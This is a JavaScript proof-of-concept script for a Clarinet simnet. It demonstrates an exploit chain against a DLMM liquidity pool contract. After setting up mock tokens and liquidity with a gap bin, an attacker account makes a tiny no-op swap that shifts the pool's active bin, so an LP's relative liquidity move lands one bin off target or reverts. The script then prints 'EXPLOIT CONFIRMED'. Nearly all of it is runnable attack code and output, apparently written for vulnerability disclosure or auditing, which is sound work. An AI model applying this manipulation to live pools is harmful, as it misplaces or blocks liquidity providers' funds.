// V4: Full exploit chain with measurable LP loss.
// Setup → natural walk → attacker no-op shift → LP move-relative-liquidity-multi
// → measure LP's actual destination bin vs intended.
// Run: node scripts/run-poc-v4.mjs

import { initSimnet } from '@stacks/clarinet-sdk';
import { Cl } from '@stacks/transactions';

const simnet = await initSimnet();
const accounts = simnet.getAccounts();
const deployer = accounts.get('deployer');
const alice = accounts.get('wallet_1');
const bob = accounts.get('wallet_2');

function call(c, fn, args, s) { return simnet.callPublicFn(c, fn, args, s); }
function rov(c, fn, args, s = deployer) { return simnet.callReadOnlyFn(c, fn, args, s); }
function unwrapInt(r) { return r.value.value; }
function unwrapUint(r) { return r.value.value; }
function unwrapTuple(r) { return r.value.value; }

const POOL_NAME = 'dlmm-pool-sbtc-usdc-v-1-1';
const POOL = `${deployer}.${POOL_NAME}`;
const X_TOK = `${deployer}.mock-sbtc-token`;
const Y_TOK = `${deployer}.mock-usdc-token`;

// ===== Setup =====
console.log('Setup: mint tokens, add bin-step, create pool, deposit liquidity at -5..5 (gap at bin 4)');
call('mock-sbtc-token', 'mint', [Cl.uint(1_000_000_000_000n), Cl.principal(deployer)], deployer);
call('mock-usdc-token', 'mint', [Cl.uint(500_000_000_000_000n), Cl.principal(deployer)], deployer);
call('mock-sbtc-token', 'mint', [Cl.uint(10_000_000_000n), Cl.principal(alice)], deployer);
call('mock-usdc-token', 'mint', [Cl.uint(5_000_000_000_000n), Cl.principal(alice)], deployer);

// bin factors
const SCALE = 100_000_000n;
const CENTER = 500;
const factors = [];
for (let i = 0; i < 1001; i++) factors.push(Cl.uint(SCALE - BigInt(CENTER) + BigInt(i)));
call('dlmm-core-v-1-1', 'add-bin-step', [Cl.uint(25n), Cl.list(factors)], deployer);

call('dlmm-core-v-1-1', 'create-pool', [
  Cl.contractPrincipal(deployer, POOL_NAME),
  Cl.contractPrincipal(deployer, 'mock-sbtc-token'),
  Cl.contractPrincipal(deployer, 'mock-usdc-token'),
  Cl.uint(10_000_000n), Cl.uint(5_000_000_000n), Cl.uint(1000n),
  Cl.uint(1000n), Cl.uint(3000n),
  Cl.uint(1000n), Cl.uint(3000n),
  Cl.uint(25n), Cl.uint(900n), Cl.bool(false), Cl.none(),
  Cl.principal(deployer),
  Cl.stringAscii('https://bitflow.finance/dlmm'),
  Cl.bool(true)
], deployer);

// Add liquidity at -5, -3, -2, -1, 1, 2, 3, 5 (gap at 4)
const lpBins = [
  { bin: -5n, x: 0n,           y: 2_500_000_000n },
  { bin: -3n, x: 0n,           y: 2_500_000_000n },
  { bin: -2n, x: 0n,           y: 2_500_000_000n },
  { bin: -1n, x: 0n,           y: 2_500_000_000n },
  { bin:  1n, x: 5_000_000n,   y: 0n },
  { bin:  2n, x: 5_000_000n,   y: 0n },
  { bin:  3n, x: 5_000_000n,   y: 0n },
  { bin:  5n, x: 5_000_000n,   y: 0n },
];
for (const { bin, x, y } of lpBins) {
  const r = call('dlmm-core-v-1-1', 'add-liquidity', [
    Cl.contractPrincipal(deployer, POOL_NAME),
    Cl.contractPrincipal(deployer, 'mock-sbtc-token'),
    Cl.contractPrincipal(deployer, 'mock-usdc-token'),
    Cl.int(bin), Cl.uint(x), Cl.uint(y),
    Cl.uint(1n), Cl.uint(1_000_000n), Cl.uint(1_000_000n)
  ], deployer);
  if (r.result.type === 'err') {
    console.log(`  add-liquidity FAILED at bin ${bin}:`, r.result);
    process.exit(1);
  }
}

// ===== Verify gap at bin 4 =====
const gapResp = rov(POOL_NAME, 'get-bin-balances', [Cl.uint(504n)]).result;
const gap = unwrapTuple(gapResp);
console.log(`bin 4 (gap) before walk: bin-shares=${gap['bin-shares'].value}, x=${gap['x-balance'].value}, y=${gap['y-balance'].value}`);

// ===== Alice walks active-bin to bin 4 via 4× real swap-y-for-x =====
console.log('\nAlice walks active-bin 0 → 4 via 4 real swap-y-for-x calls');
for (let i = 0; i < 4; i++) {
  const cur = unwrapInt(rov(POOL_NAME, 'get-active-bin-id', []).result);
  call('dlmm-core-v-1-1', 'swap-y-for-x', [
    Cl.contractPrincipal(deployer, POOL_NAME),
    Cl.contractPrincipal(deployer, 'mock-sbtc-token'),
    Cl.contractPrincipal(deployer, 'mock-usdc-token'),
    Cl.int(cur), Cl.uint(10_000_000_000n)
  ], alice);
}
const activeAfterWalk = unwrapInt(rov(POOL_NAME, 'get-active-bin-id', []).result);
console.log(`active-bin-id after natural walk: ${activeAfterWalk}`);

// ===== Charlie (the LP) is about to call move-relative-liquidity-multi =====
// Charlie's intent: move shares from bin 5 (X-only) to bin (active + 0) = active.
// Charlie reads active = 4 right before submitting. He expects to land at bin 4.
// Charlie's tx will pass `active-bin-id-offset = 0` to liquidity router.

const charlieIntendedTargetBin = activeAfterWalk; // 4

// LP holds shares at bin 1 (alice drained X from it, so bin 1 now has y > 0, x = 0).
// LP wants to consolidate by moving bin-1 shares to the current active bin (intent target = 4).
// LP submits with from-bin=1, offset=0. Expected target: active (4) + 0 = 4.

const bin1Before = unwrapTuple(rov(POOL_NAME, 'get-bin-balances', [Cl.uint(501n)]).result);
console.log(`\nDeployer's bin 1 (LP source, after alice's drain): x=${bin1Before['x-balance'].value}, y=${bin1Before['y-balance'].value}, shares=${bin1Before['bin-shares'].value}`);
const bin4Before = unwrapTuple(rov(POOL_NAME, 'get-bin-balances', [Cl.uint(504n)]).result);
console.log(`Intended destination bin 4 (active): x=${bin4Before['x-balance'].value}, y=${bin4Before['y-balance'].value}, shares=${bin4Before['bin-shares'].value}`);
const bin5Before = unwrapTuple(rov(POOL_NAME, 'get-bin-balances', [Cl.uint(505n)]).result);
console.log(`Manipulated-target bin 5: x=${bin5Before['x-balance'].value}, y=${bin5Before['y-balance'].value}, shares=${bin5Before['bin-shares'].value}`);

// Bob attacks
console.log('\n--- ATTACK: Bob (zero balances) calls swap-y-for-x at empty bin 4 ---');
call('dlmm-core-v-1-1', 'swap-y-for-x', [
  Cl.contractPrincipal(deployer, POOL_NAME),
  Cl.contractPrincipal(deployer, 'mock-sbtc-token'),
  Cl.contractPrincipal(deployer, 'mock-usdc-token'),
  Cl.int(4n), Cl.uint(1n)
], bob);
const activeAfterAttack = unwrapInt(rov(POOL_NAME, 'get-active-bin-id', []).result);
console.log(`active-bin-id after Bob's no-op shift: ${activeAfterAttack}`);

// LP submits move-relative-liquidity-multi: from-bin=1, offset=0
// At submission time LP read active=4. Expected target = 4+0 = 4.
// After Bob, active=5, so router will compute target = 5+0 = 5.
console.log('\n--- LP submits move-relative-liquidity-multi: from-bin=1, offset=0 (expecting target=4) ---');

const deployerSharesBin1 = unwrapUint(rov(POOL_NAME, 'get-balance', [Cl.uint(501n), Cl.principal(deployer)]).result);
console.log(`Deployer's dlp shares at bin 1: ${deployerSharesBin1}`);

// Try a scenario where the move succeeds at WRONG bin (redirect, not DoS):
// LP wants to move bin -1 (Y-only) to active+10 = bin 14 (intended).
// After attack: target = 5+10 = 15 (off-by-one redirect).
// Both bins 14 and 15 are empty so no imbalance fee → tx succeeds at wrong bin.
const moveAmount = deployerSharesBin1 / 2n;
const positions = Cl.list([
  Cl.tuple({
    'pool-trait': Cl.contractPrincipal(deployer, POOL_NAME),
    'x-token-trait': Cl.contractPrincipal(deployer, 'mock-sbtc-token'),
    'y-token-trait': Cl.contractPrincipal(deployer, 'mock-usdc-token'),
    'from-bin-id': Cl.int(-1n),
    'active-bin-id-offset': Cl.int(10n),
    'amount': Cl.uint(unwrapUint(rov(POOL_NAME, 'get-balance', [Cl.uint(499n), Cl.principal(deployer)]).result) / 2n),
    'min-dlp': Cl.uint(1n),
    'max-x-liquidity-fee': Cl.uint(1_000_000n),
    'max-y-liquidity-fee': Cl.uint(1_000_000n),
  })
]);

const moveResp = call('dlmm-liquidity-router-v-1-1', 'move-relative-liquidity-multi', [positions], deployer);
console.log('Move result:', moveResp.result.type === 'ok' ? 'OK' : JSON.stringify(moveResp.result));

// Where did shares actually end up? Intended bin 14 (unsigned 514) vs manipulated bin 15 (unsigned 515).
const sharesIntended = unwrapUint(rov(POOL_NAME, 'get-balance', [Cl.uint(514n), Cl.principal(deployer)]).result);
const sharesActual = unwrapUint(rov(POOL_NAME, 'get-balance', [Cl.uint(515n), Cl.principal(deployer)]).result);
console.log(`\nDeployer's shares after move:`);
console.log(`  bin 14 (intended destination): ${sharesIntended}`);
console.log(`  bin 15 (manipulated destination): ${sharesActual}`);

const bin14After = unwrapTuple(rov(POOL_NAME, 'get-bin-balances', [Cl.uint(514n)]).result);
const bin15After = unwrapTuple(rov(POOL_NAME, 'get-bin-balances', [Cl.uint(515n)]).result);
console.log(`Pool balances:`);
console.log(`  bin 14: x=${bin14After['x-balance'].value}, y=${bin14After['y-balance'].value}, shares=${bin14After['bin-shares'].value}`);
console.log(`  bin 15: x=${bin15After['x-balance'].value}, y=${bin15After['y-balance'].value}, shares=${bin15After['bin-shares'].value}`);

console.log('\n=== VERDICT ===');
if (moveResp.result.type === 'ok' && sharesIntended === 0n && sharesActual > 0n) {
  console.log('>>> EXPLOIT CONFIRMED: LP shares moved to bin 15 instead of intended bin 14 <<<');
  console.log(`Bin step = 25 bps, so bin 15 vs bin 14 = 25 bps off-target price`);
  console.log('LP\'s position now sits at a price tier 0.25% above intent.');
} else if (moveResp.result.type === 'err') {
  console.log('>>> DoS CONFIRMED: LP tx reverted because the manipulated destination triggered an unmet condition <<<');
  console.log(`Error code: u${moveResp.result.value.value}`);
  console.log('Without Bob\'s attack, the tx would have targeted bin 14. With it, it targeted bin 15 — different liquidity composition → fee / sanity check failure → revert.');
}
